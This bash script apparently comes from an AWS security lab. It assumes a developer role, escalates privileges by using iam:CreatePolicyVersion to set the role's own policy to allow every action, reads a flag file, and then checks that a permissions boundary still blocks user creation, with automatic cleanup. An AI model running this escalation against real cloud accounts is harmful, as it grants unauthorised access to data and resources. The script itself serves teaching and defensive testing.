#!/usr/bin/env bash
# Escalates through iam:CreatePolicyVersion and shows where the boundary stops it.
# shellcheck source=scripts/lib.sh
source "$(dirname "$0")/../../scripts/lib.sh"
require_lab_account
ROLE_ARN="$(tf_out s2_role_arn)"
POLICY_ARN="$(tf_out s2_policy_arn)"
BUCKET="$(tf_out s2_canary_bucket)"
PROBE_USER="aws-sec-lab-lab-s2-should-not-exist"

default_version() { aws iam get-policy --policy-arn "${POLICY_ARN}" --query Policy.DefaultVersionId --output text; }
ORIGINAL="$(default_version)"

restore() {
  local current
  current="$(default_version)"
  if [[ "${current}" != "${ORIGINAL}" ]]; then
    log "Remediating: back to policy version ${ORIGINAL}, deleting ${current}"
    aws iam set-default-policy-version --policy-arn "${POLICY_ARN}" --version-id "${ORIGINAL}"
    aws iam delete-policy-version --policy-arn "${POLICY_ARN}" --version-id "${current}"
  fi
  aws iam delete-user --user-name "${PROBE_USER}" >/dev/null 2>&1 || true
}
trap restore EXIT

log "Assuming the developer role"
read -r KEY SECRET TOKEN < <(aws sts assume-role --role-arn "${ROLE_ARN}" --role-session-name s2-attacker \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
as_role() { env -u AWS_PROFILE AWS_ACCESS_KEY_ID="${KEY}" AWS_SECRET_ACCESS_KEY="${SECRET}" AWS_SESSION_TOKEN="${TOKEN}" "$@"; }

log "1. Read the flag before the escalation"
expect_denied as_role aws s3 cp "s3://${BUCKET}/flag.txt" -

log "2. Rewrite its own policy to Action:* (CreatePolicyVersion)"
as_role aws iam create-policy-version --policy-arn "${POLICY_ARN}" --set-as-default \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' \
  --query PolicyVersion.VersionId --output text

log "3. Read the flag after the escalation"
retry as_role aws s3 cp "s3://${BUCKET}/flag.txt" - || die "the flag is still not readable"

log "4. The permissions boundary still holds"
expect_denied as_role aws iam create-user --user-name "${PROBE_USER}"
expect_denied as_role aws s3api list-buckets
pause "$@"
